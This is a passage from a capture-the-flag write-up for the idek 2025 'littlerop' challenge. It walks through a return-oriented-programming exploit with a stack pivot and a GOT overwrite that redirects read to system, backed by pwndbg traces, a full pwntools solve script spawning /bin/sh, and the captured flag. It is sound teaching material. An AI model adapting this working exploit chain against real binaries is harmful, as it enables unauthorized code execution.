03:0018│     0x404058 ◂— 0
04:0020│     0x404060 (stderr@GLIBC_2.2.5) —▸ 0x71d5d181b6a0 (_IO_2_1_stderr_) ◂— 0xfbad2087
05:0028│     0x404068 (completed) ◂— 0
... ↓        2 skipped
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0         0x4011c1 vuln+36
   1   0x71d5d181b780 _IO_2_1_stdout_
   2              0x0 None
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> x/32bx 0x404018
0x404018 <setbuf@got.plt>:      0xaa    0x7f    0x68    0xd1    0xd5    0x71    0x00    0x00
0x404020 <read@got.plt>:        0xd0    0x47    0x71    0xd1    0xd5    0x71    0x00    0x00
0x404028:       0x00    0x00    0x00    0x00    0x00    0x00    0x00    0x00
0x404030:       0x00    0x00    0x00    0x00    0x00    0x00    0x00    0x00
```

Well, partial success. We've successfully overwritten the GOT entry, and we can confirm it points to the gadget we want:

```
pwndbg> x/4i 0x71d5d1687faa
   0x71d5d1687faa <__GI_rewind+138>:    pop    rbx
   0x71d5d1687fab <__GI_rewind+139>:    pop    rbp
   0x71d5d1687fac <__GI_rewind+140>:    ret
   0x71d5d1687fad <__GI_rewind+141>:    nop    DWORD PTR [rax]
```

However, when we `ret` from `vuln`, our return address is now pointing into some data of `stdout`, which we don't want! We could fix this if we could write `0x30` bytes, meaning we'd
overwrite the return address and have full control. However, that would require us to also write the intermediate bytes, which we don't know.

The solution to this is to perform *another* write before this, pre-loading `0x404038` with a pair of `rbp` / `rip` which we control. Since we're free to overwrite anything we want
after `0x404038` (as it's all just I/O stream objects), we can perform a full `0x30` byte read and return control to our chain by pivoting the stack back.

```python
    # killchain will be placed at newest_buffer
    killchain = b''

    killchain += p64(setbuf_got + 0x20 + 0x20) + p64(vuln + 12)
    killchain += p64(setbuf_got + 0x20) + p64(vuln + 12)

    killchain = killchain + cyclic(0x80 - len(killchain))

    if True:
        # First read of killchain: read in data to `newest_buffer`, pivot stack to `newer_buffer + 0x10`
        ...

    ...

    if True:
        # Fourth read of killchain: read in data to `newest_buffer + 0x60`
        rbp = newest_buffer
        rip = pivot
        r.send(killchain[0x60:0x80] + p64(rbp) + p64(rip))

    # Pre-load `rbp` and `rsp` of our final write to return control to killchain, and pivot back to `killchain + 0x10`
    if True:
        rbp = newest_buffer + 0x10
        rip = pivot

        preload_rbp = newest_buffer + 0x20
        preload_rip = pivot

        r.send(p64(preload_rbp) + p64(preload_rip) + cyclic(0x10) + p64(rbp) + p64(rip))

    # Low byte overwrite
    r.send(b'\xaa')
```

```
pwndbg> ni

Breakpoint 1, 0x00000000004011c1 in vuln ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
 RAX  1
 RBX  0
 RCX  0x77afcc9147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
 RDI  0
 RSI  0x404018 (setbuf@got[plt]) —▸ 0x77afcc887faa (rewind+138) ◂— pop rbx
 R8   0x77afcca1bf10 (initial+16) ◂— 4
 R9   0x77afccb6b040 ◂— endbr64
 R10  0x77afcc8065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7fff98a5f008 —▸ 0x7fff98a5fac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x77afccb9f040 (_rtld_global) —▸ 0x77afccba02e0 ◂— 0
*RBP  0x404a20 ◂— 'aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaa'
*RSP  0x404040 (stdout@GLIBC_2.2.5) —▸ 0x4011c0 (vuln+35) ◂— leave
*RIP  0x4011c1 (vuln+36) ◂— ret
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
   0x4011c0 <vuln+35>    leave
b+ 0x4011c1 <vuln+36>    ret                                <vuln+35>
    ↓
   0x4011c0 <vuln+35>    leave
b+ 0x4011c1 <vuln+36>    ret                                <vuln+35>
    ↓
   0x4011c0 <vuln+35>    leave
 ► 0x4011c1 <vuln+36>    ret                                <vuln+35>
    ↓
   0x4011c0 <vuln+35>    leave
b+ 0x4011c1 <vuln+36>    ret                                <vuln+35>
    ↓
   0x4011c0 <vuln+35>    leave
b+ 0x4011c1 <vuln+36>    ret                                <vuln+35>
    ↓
   0x4011c0 <vuln+35>    leave
────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x404040 (stdout@GLIBC_2.2.5) —▸ 0x4011c0 (vuln+35) ◂— leave
01:0008│-9d8 0x404048 ◂— 0x6161616261616161 ('aaaabaaa')
02:0010│-9d0 0x404050 (stdin@GLIBC_2.2.5) ◂— 0x6161616461616163 ('caaadaaa')
03:0018│-9c8 0x404058 —▸ 0x404a10 —▸ 0x404038 —▸ 0x404a20 ◂— 'aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaa'
04:0020│-9c0 0x404060 (stderr@GLIBC_2.2.5) —▸ 0x4011c0 (vuln+35) ◂— leave
05:0028│-9b8 0x404068 (completed) ◂— 0
... ↓        2 skipped
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0         0x4011c1 vuln+36
   1         0x4011c0 vuln+35
   2 0x6161616461616163 None
   3 0x6161616661616165 None
   4 0x6161616861616167 None
   5 0x6161616a61616169 None
   6 0x6161616c6161616b None
   7 0x6161616e6161616d None
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> x/32bx 0x404038
0x404038:       0x20    0x4a    0x40    0x00    0x00    0x00    0x00    0x00
0x404040 <stdout@GLIBC_2.2.5>:  0xc0    0x11    0x40    0x00    0x00    0x00    0x00    0x00
0x404048:       0x61    0x61    0x61    0x61    0x62    0x61    0x61    0x61
0x404050 <stdin@GLIBC_2.2.5>:   0x63    0x61    0x61    0x61    0x64    0x61    0x61    0x61
```

Now, we're able to return control to the chain as intended.

1. (DONE) Point `read` at (`setbuf@got.plt` + 0x20) and pre-load a pivot to return us to the killchain
2. (DONE) Point `read` at the GOT entry for `setbuf` and overwrite the low byte with `0xaa`
3. Call `setbuf@plt`, which is now pointing at the `pop rbx ; pop rbp ; ret` gadget. Pop `rbx = &(pop rdi ; ret) - &read` and `rbp = &read@got.plt + 0x3d`
4. Call `add dword ptr [rbp - 0x3d], ebx ; nop ; ret`, thus setting `read` to point to `pop rdi`
5. Call `read@plt` (aka `pop rdi`). Pop `rdi = "/bin/sh\0"`
6. Call `setbuf@plt` again, and pop `rbx = &(system) - &(pop rdi ; ret)` and `rbp = &read@got.plt + 0x3d`
7. Call `add dword ptr [rbp - 0x3d], ebx ; nop ; ret`, thus setting `read` to point to `system`
8. Call `read@plt` (aka `system` now). Win!

Writing the rest of the chain is quite trivial. The full script is shown below:

```python
#!/usr/bin/env python3

from pwn import *

exe = ELF("./chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = exe
context.terminal = ['tmux', 'splitw', '-h']

exe_rop = ROP(exe)
libc_rop = ROP(libc)
vuln = exe.symbols['vuln']
pivot = exe_rop.leave.address

libc_setbuf = libc.symbols['setbuf']
libc_read = libc.symbols['read']
libc_system = libc.symbols['system']
write_rbp = 0x40113c
pop_rdi = libc_rop.rdi.address

setbuf_plt = exe.plt['setbuf']
read_plt = exe.plt['read']
setbuf_got = exe.got['setbuf']
read_got = exe.got['read']

new_buffer = 0x404800
newer_buffer = 0x404900
newest_buffer = 0x404a00

def conn():
    r = gdb.debug([exe.path], """
b *0x4011c1
c
""")
    return r

def main():
    r = conn()

    if True:
        # First read: set `rbp-0x20` to `new_buffer` and re-enter read
        rbp = new_buffer + 0x20
        rip = vuln + 12
        r.send(cyclic(0x20) + p64(rbp) + p64(rip))

    if True:
        # Second read: write our initial chain into `new_buffer` and pivot the stack there
        rbp = new_buffer    # return to [1] below
        rip = pivot

        # Third read: set `rbp-0x20` to `newer_buffer` and re-enter read ([1])
        chain = p64(newer_buffer + 0x20) + p64(vuln + 12)
        #             set `rbp-0x20` to `newer_buffer+0x20` and re-enter read ([2])
        chain += p64(newer_buffer + 0x40) + p64(vuln + 12)

        # chain will be placed at new_buffer

        r.send(chain + p64(rbp) + p64(rip))

    # payload will be placed at newer_buffer
    payload = p64(newest_buffer + 0x20) + p64(vuln + 12) \
            + p64(newest_buffer + 0x40) + p64(vuln + 12) \
            + p64(newest_buffer + 0x60) + p64(vuln + 12) \
            + p64(newest_buffer + 0x80) + p64(vuln + 12)

    if True:
        # First read of intermediate 0x40 buffer: read in data to `newer_buffer`, and pivot the stack to return control to [2]
        rbp = new_buffer + 0x10
        rip = pivot
        r.send(payload[0x00:0x20] + p64(rbp) + p64(rip))
    if True:
        # Second read of intermediate 0x40 buffer: read in data to `newer_buffer + 0x20`, and pivot the stack to return control to the chain in `payload`
        rbp = newer_buffer
        rip = pivot
        r.send(payload[0x20:0x40] + p64(rbp) + p64(rip))

    # killchain will be placed at newest_buffer
    killchain = b''

    # 1. Point `read` at (`setbuf@got.plt` + 0x20) and pre-load a pivot to return us to the killchain
    killchain += p64(setbuf_got + 0x20 + 0x20) + p64(vuln + 12)
    # 2. Point `read` at the GOT entry for `setbuf` and overwrite the low byte with `0xaa`
    killchain += p64(setbuf_got + 0x20) + p64(vuln + 12)
    # 3. /bin/sh acts as a dummy rbp for landing.
    #    Call `setbuf@plt`, which is now pointing at the `pop rbx ; pop rbp ; ret` gadget. Pop `rbx = &(pop rdi ; ret) - &read` and `rbp = &read@got.plt + 0x3d`
    binsh_offset = len(killchain)
    killchain += b'/bin/sh\0' + p64(setbuf_plt) + p64(pop_rdi - libc_read, signed=True) + p64(read_got + 0x3d)
    # 4. Call `add dword ptr [rbp - 0x3d], ebx ; nop ; ret`, thus setting `read` to point to `pop rdi`
    killchain += p64(write_rbp)
    # 5. Call `read@plt` (aka `pop rdi`). Pop `rdi = "/bin/sh\0"`
    killchain += p64(read_plt) + p64(newest_buffer + binsh_offset)
    # 6. Call `setbuf@plt` again, and pop `rbx = &(system) - &(pop rdi ; ret)` and `rbp = &read@got.plt + 0x3d`
    killchain += p64(setbuf_plt) + p64(libc_system - pop_rdi, signed=True) + p64(read_got + 0x3d)
    # 7. Call `add dword ptr [rbp - 0x3d], ebx ; nop ; ret`, thus setting `read` to point to `system`
    killchain += p64(write_rbp)
    # 8. Call `read@plt` (aka `system` now). Win!
    killchain += p64(read_plt)

    killchain = killchain + cyclic(0x80 - len(killchain))
    assert len(killchain) == 0x80

    if True:
        # First read of killchain: read in data to `newest_buffer`, pivot stack to `newer_buffer + 0x10`
        rbp = newer_buffer + 0x10
        rip = pivot
        r.send(killchain[0x00:0x20] + p64(rbp) + p64(rip))
    if True:
        # Second read of killchain: read in data to `newest_buffer + 0x20`, pivot stack to `newer_buffer + 0x10`
        rbp = newer_buffer + 0x20
        rip = pivot
        r.send(killchain[0x20:0x40] + p64(rbp) + p64(rip))
    if True:
        # Third read of killchain: read in data to `newest_buffer + 0x40`, pivot stack to `newer_buffer + 0x10`
        rbp = newer_buffer + 0x30
        rip = pivot
        r.send(killchain[0x40:0x60] + p64(rbp) + p64(rip))
    if True:
        # Fourth read of killchain: read in data to `newest_buffer + 0x60`
        rbp = newest_buffer
        rip = pivot
        r.send(killchain[0x60:0x80] + p64(rbp) + p64(rip))

    # Pre-load `rbp` and `rsp` of our final write to return control to killchain, and pivot back to `killchain + 0x10`
    if True:
        rbp = newest_buffer + 0x10
        rip = pivot

        preload_rbp = newest_buffer + 0x20
        preload_rip = pivot

        r.send(p64(preload_rbp) + p64(preload_rip) + cyclic(0x10) + p64(rbp) + p64(rip))

    # Low byte overwrite
    r.send(b'\xaa')

    r.interactive()


if __name__ == "__main__":
    main()
```

As we step through in our debugger, we can observe various parts of the attack:

```
pwndbg>
0x000000000040113f in __do_global_dtors_aux ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
 RAX  1
 RBX  0xfffffffffff15c15
 RCX  0x73a60ad147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
 RDI  0
 RSI  0x404018 (setbuf@got[plt]) —▸ 0x73a60ac87faa (rewind+138) ◂— pop rbx
 R8   0x73a60ae1bf10 (initial+16) ◂— 4
 R9   0x73a60af51040 ◂— endbr64
 R10  0x73a60ac065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7fffd5a1ad68 —▸ 0x7fffd5a1bac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x73a60af85040 (_rtld_global) —▸ 0x73a60af862e0 ◂— 0
 RBP  0x40405d ◂— 0x4011c0000000
 RSP  0x404a48 —▸ 0x401064 (read@plt+4) ◂— bnd jmp qword ptr [rip + 0x2fb5]
*RIP  0x40113f (__do_global_dtors_aux+31) ◂— nop
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
   0x401054       <setbuf@plt+4>                bnd jmp qword ptr [rip + 0x2fbd]   <rewind+138>
    ↓
   0x73a60ac87faa <rewind+138>                  pop    rbx     RBX => 0xfffffffffff15c15
   0x73a60ac87fab <rewind+139>                  pop    rbp     RBP => 0x40405d
   0x73a60ac87fac <rewind+140>                  ret                                <__do_global_dtors_aux+28>
    ↓
   0x40113c       <__do_global_dtors_aux+28>    add    dword ptr [rbp - 0x3d], ebx     [read@got[plt]] <= 0xac2a3e5 (0xad147d0 + 0xfff15c15)
 ► 0x40113f       <__do_global_dtors_aux+31>    nop
   0x401140       <__do_global_dtors_aux+32>    ret                                <read@plt+4>
    ↓
   0x401064       <read@plt+4>                  bnd jmp qword ptr [rip + 0x2fb5]   <iconv+197>
    ↓
   0x73a60ac2a3e5 <iconv+197>                   pop    rdi                             RDI => 0x404a20
   0x73a60ac2a3e6 <iconv+198>                   ret                                <setbuf@plt+4>
    ↓
   0x401054       <setbuf@plt+4>                bnd jmp qword ptr [rip + 0x2fbd]   <rewind+138>
────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x404a48 —▸ 0x401064 (read@plt+4) ◂— bnd jmp qword ptr [rip + 0x2fb5]
01:0008│+9f3 0x404a50 —▸ 0x404a20 ◂— 0x68732f6e69622f /* '/bin/sh' */
02:0010│+9fb 0x404a58 —▸ 0x401054 (setbuf@plt+4) ◂— bnd jmp qword ptr [rip + 0x2fbd]
03:0018│+a03 0x404a60 ◂— 0x2698b
04:0020│+a0b 0x404a68 —▸ 0x40405d ◂— 0x4011c0000000
05:0028│+a13 0x404a70 —▸ 0x40113c (__do_global_dtors_aux+28) ◂— add dword ptr [rbp - 0x3d], ebx
06:0030│+a1b 0x404a78 —▸ 0x401064 (read@plt+4) ◂— bnd jmp qword ptr [rip + 0x2fb5]
07:0038│+a23 0x404a80 —▸ 0x404a00 —▸ 0x404058 —▸ 0x404a10 —▸ 0x404038 ◂— ...
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0         0x40113f __do_global_dtors_aux+31
   1         0x401064 read@plt+4
   2         0x404a20 None
   3         0x401054 setbuf@plt+4
   4          0x2698b None
   5         0x40405d None
   6         0x40113c __do_global_dtors_aux+28
   7         0x401064 read@plt+4
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
```

Here, we've overwritten `read` to `pop rdi ; ret`.

```
pwndbg>
0x000073a60ac2a3e6      94      in ./iconv/iconv.c
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
 RAX  1
 RBX  0xfffffffffff15c15
 RCX  0x73a60ad147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
*RDI  0x404a20 ◂— 0x68732f6e69622f /* '/bin/sh' */
 RSI  0x404018 (setbuf@got[plt]) —▸ 0x73a60ac87faa (rewind+138) ◂— pop rbx
 R8   0x73a60ae1bf10 (initial+16) ◂— 4
 R9   0x73a60af51040 ◂— endbr64
 R10  0x73a60ac065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7fffd5a1ad68 —▸ 0x7fffd5a1bac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x73a60af85040 (_rtld_global) —▸ 0x73a60af862e0 ◂— 0
 RBP  0x40405d ◂— 0x4011c0000000
*RSP  0x404a58 —▸ 0x401054 (setbuf@plt+4) ◂— bnd jmp qword ptr [rip + 0x2fbd]
*RIP  0x73a60ac2a3e6 (iconv+198) ◂— ret
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
   0x40113c       <__do_global_dtors_aux+28>    add    dword ptr [rbp - 0x3d], ebx     [read@got[plt]] <= 0xac2a3e5 (0xad147d0 + 0xfff15c15)
   0x40113f       <__do_global_dtors_aux+31>    nop
   0x401140       <__do_global_dtors_aux+32>    ret                                <read@plt+4>
    ↓
   0x401064       <read@plt+4>                  bnd jmp qword ptr [rip + 0x2fb5]   <iconv+197>
    ↓
   0x73a60ac2a3e5 <iconv+197>                   pop    rdi                             RDI => 0x404a20
 ► 0x73a60ac2a3e6 <iconv+198>                   ret                                <setbuf@plt+4>
    ↓
   0x401054       <setbuf@plt+4>                bnd jmp qword ptr [rip + 0x2fbd]   <rewind+138>
    ↓
   0x73a60ac87faa <rewind+138>                  pop    rbx     RBX => 0x2698b
   0x73a60ac87fab <rewind+139>                  pop    rbp     RBP => 0x40405d
   0x73a60ac87fac <rewind+140>                  ret                                <__do_global_dtors_aux+28>
    ↓
   0x40113c       <__do_global_dtors_aux+28>    add    dword ptr [rbp - 0x3d], ebx     [read@got[plt]] <= 0xac50d70 (0xac2a3e5 + 0x2698b)
────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x404a58 —▸ 0x401054 (setbuf@plt+4) ◂— bnd jmp qword ptr [rip + 0x2fbd]
01:0008│+a03 0x404a60 ◂— 0x2698b
02:0010│+a0b 0x404a68 —▸ 0x40405d ◂— 0x4011c0000000
03:0018│+a13 0x404a70 —▸ 0x40113c (__do_global_dtors_aux+28) ◂— add dword ptr [rbp - 0x3d], ebx
04:0020│+a1b 0x404a78 —▸ 0x401064 (read@plt+4) ◂— bnd jmp qword ptr [rip + 0x2fb5]
05:0028│+a23 0x404a80 —▸ 0x404a00 —▸ 0x404058 —▸ 0x404a10 —▸ 0x404038 ◂— ...
06:0030│+a2b 0x404a88 —▸ 0x4011c0 (vuln+35) ◂— leave
07:0038│+a33 0x404a90 ◂— 0
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0   0x73a60ac2a3e6 iconv+198
   1         0x401054 setbuf@plt+4
   2          0x2698b None
   3         0x40405d None
   4         0x40113c __do_global_dtors_aux+28
   5         0x401064 read@plt+4
   6         0x404a00 None
   7         0x4011c0 vuln+35
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
```

Here, we've popped `rdi` and pointed it at `"/bin/sh\0"`.

```
pwndbg> ni
0x000000000040113f in __do_global_dtors_aux ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
 RAX  1
 RBX  0x2698b
 RCX  0x73a60ad147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
 RDI  0x404a20 ◂— 0x68732f6e69622f /* '/bin/sh' */
 RSI  0x404018 (setbuf@got[plt]) —▸ 0x73a60ac87faa (rewind+138) ◂— pop rbx
 R8   0x73a60ae1bf10 (initial+16) ◂— 4
 R9   0x73a60af51040 ◂— endbr64
 R10  0x73a60ac065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7fffd5a1ad68 —▸ 0x7fffd5a1bac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x73a60af85040 (_rtld_global) —▸ 0x73a60af862e0 ◂— 0
 RBP  0x40405d ◂— 0x4011c0000000
 RSP  0x404a78 —▸ 0x401064 (read@plt+4) ◂— bnd jmp qword ptr [rip + 0x2fb5]
*RIP  0x40113f (__do_global_dtors_aux+31) ◂— nop
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
   0x401054       <setbuf@plt+4>                bnd jmp qword ptr [rip + 0x2fbd]   <rewind+138>
    ↓
   0x73a60ac87faa <rewind+138>                  pop    rbx     RBX => 0x2698b
   0x73a60ac87fab <rewind+139>                  pop    rbp     RBP => 0x40405d
   0x73a60ac87fac <rewind+140>                  ret                                <__do_global_dtors_aux+28>
    ↓
   0x40113c       <__do_global_dtors_aux+28>    add    dword ptr [rbp - 0x3d], ebx     [read@got[plt]] <= 0xac50d70 (0xac2a3e5 + 0x2698b)
 ► 0x40113f       <__do_global_dtors_aux+31>    nop
   0x401140       <__do_global_dtors_aux+32>    ret                                <read@plt+4>
    ↓
   0x401064       <read@plt+4>                  bnd jmp qword ptr [rip + 0x2fb5]   <system>
    ↓
   0x73a60ac50d70 <system>                      endbr64
   0x73a60ac50d74 <system+4>                    test   rdi, rdi     0x404a20 & 0x404a20     EFLAGS => 0x202 [ cf pf af zf sf IF df of ]
   0x73a60ac50d77 <system+7>                    je     system+16                   <system+16>
────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x404a78 —▸ 0x401064 (read@plt+4) ◂— bnd jmp qword ptr [rip + 0x2fb5]
01:0008│+a23 0x404a80 —▸ 0x404a00 —▸ 0x404058 —▸ 0x404a10 —▸ 0x404038 ◂— ...
02:0010│+a2b 0x404a88 —▸ 0x4011c0 (vuln+35) ◂— leave
03:0018│+a33 0x404a90 ◂— 0
... ↓        4 skipped
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0         0x40113f __do_global_dtors_aux+31
   1         0x401064 read@plt+4
   2         0x404a00 None
   3         0x4011c0 vuln+35
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
```

Finally, we overwrite `read` to be `system`, and can successfully jump into `system`...

```
Program received signal SIGSEGV, Segmentation fault.
Download failed: Invalid argument.  Continuing without source file ./stdlib/../sysdeps/unix/sysv/linux/sigsetops.h.
0x000073a60ac50973 in __sigemptyset (set=<optimized out>) at ../sysdeps/unix/sysv/linux/sigsetops.h:54
warning: 54     ../sysdeps/unix/sysv/linux/sigsetops.h: No such file or directory
Download failed: Invalid argument.  Continuing without source file ./stdlib/../sysdeps/unix/sysv/linux/sigsetops.h.
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
*RAX  0
*RBX  0x404a20 ◂— 0x68732f6e69622f /* '/bin/sh' */
 RCX  0x73a60ad147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
*RDX  1
 RDI  0x404a20 ◂— 0x68732f6e69622f /* '/bin/sh' */
 RSI  0x404018 (setbuf@got[plt]) —▸ 0x73a60ac87faa (rewind+138) ◂— pop rbx
 R8   0x73a60ae1bf10 (initial+16) ◂— 4
 R9   0x73a60af51040 ◂— endbr64
 R10  0x73a60ac065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7fffd5a1ad68 —▸ 0x7fffd5a1bac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
*R13  0x73a60ae1c7a0 (quit) ◂— 0
*R14  0x73a60ae1c840 (intr) ◂— 0
 R15  0x73a60af85040 (_rtld_global) —▸ 0x73a60af862e0 ◂— 0
 RBP  0x40405d ◂— 0x4011c0000000
*RSP  0x4046c8 ◂— 0
*RIP  0x73a60ac50973 (do_system+115) ◂— movaps xmmword ptr [rsp], xmm1
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
 ► 0x73a60ac50973 <do_system+115>    movaps xmmword ptr [rsp], xmm1                   <[0x4046c8] not aligned to 16 bytes>
 ```

 Oops. Our stack is misaligned. This is a pretty easy fix: we'll just move everything back by 8 bytes on our killchain. Instead of using `/bin/sh` as a dummy `rbp`, we can just use
 whatever was in the previous slot (which happens to be `vuln+12` here).

 ```python
     # 1. Point `read` at (`setbuf@got.plt` + 0x20) and pre-load a pivot to return us to the killchain
    killchain += p64(setbuf_got + 0x20 + 0x20) + p64(vuln + 12)
    # 2. Point `read` at the GOT entry for `setbuf` and overwrite the low byte with `0xaa`
    killchain += p64(setbuf_got + 0x20) + p64(vuln + 12)
    # 3. Call `setbuf@plt`, which is now pointing at the `pop rbx ; pop rbp ; ret` gadget. Pop `rbx = &(pop rdi ; ret) - &read` and `rbp = &read@got.plt + 0x3d`
    binsh_offset = 0x78
    killchain += p64(setbuf_plt) + p64(pop_rdi - libc_read, signed=True) + p64(read_got + 0x3d)
    # 4. Call `add dword ptr [rbp - 0x3d], ebx ; nop ; ret`, thus setting `read` to point to `pop rdi`
    killchain += p64(write_rbp)
    # 5. Call `read@plt` (aka `pop rdi`). Pop `rdi = "/bin/sh\0"`
    killchain += p64(read_plt) + p64(newest_buffer + binsh_offset)
    # 6. Call `setbuf@plt` again, and pop `rbx = &(system) - &(pop rdi ; ret)` and `rbp = &read@got.plt + 0x3d`
    killchain += p64(setbuf_plt) + p64(libc_system - pop_rdi, signed=True) + p64(read_got + 0x3d)
    # 7. Call `add dword ptr [rbp - 0x3d], ebx ; nop ; ret`, thus setting `read` to point to `system`
    killchain += p64(write_rbp)
    # 8. Call `read@plt` (aka `system` now). Win!
    killchain += p64(read_plt)
    # /bin/sh string at the end to fix stack alignment issues
    killchain += b'/bin/sh\0'

    killchain = killchain + cyclic(0x80 - len(killchain))
    assert len(killchain) == 0x80

    if True:
        # First read of killchain: read in data to `newest_buffer`, pivot stack to `newer_buffer + 0x10`
        ...

    ...

    if True:
        # Fourth read of killchain: read in data to `newest_buffer + 0x60`
        rbp = newest_buffer
        rip = pivot
        r.send(killchain[0x60:0x80] + p64(rbp) + p64(rip))

    # Pre-load `rbp` and `rsp` of our final write to return control to killchain, and pivot back to `killchain + 0x10`
    if True:
        rbp = newest_buffer + 0x10
        rip = pivot

        preload_rbp = newest_buffer + 0x18      # [changed this!]
        preload_rip = pivot

        r.send(p64(preload_rbp) + p64(preload_rip) + cyclic(0x10) + p64(rbp) + p64(rip))

    # Low byte overwrite
    r.send(b'\xaa')
```

Now, if we run this script, we'll be able to enter into `system` without a stack alignment issue!

```
> python3 solve.py
[*] '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x3fe000)
    RUNPATH:    b'.'
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
[*] '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/libc.so.6'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
    Debuginfo:  Yes
[*] '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/ld-linux-x86-64.so.2'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
[*] Loaded 5 cached gadgets for './chall_patched'
[*] Loaded 219 cached gadgets for './libc.so.6'
[+] Starting local process '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched': pid 2454244
[*] Switching to interactive mode
$ ls
chall  chall_patched  ld-linux-x86-64.so.2  libc.so.6  solve.py
```

We can run this against the remote to get the flag: `idek{R0p_r0P_R0P_5HOW_u$_7HE_R0P}`

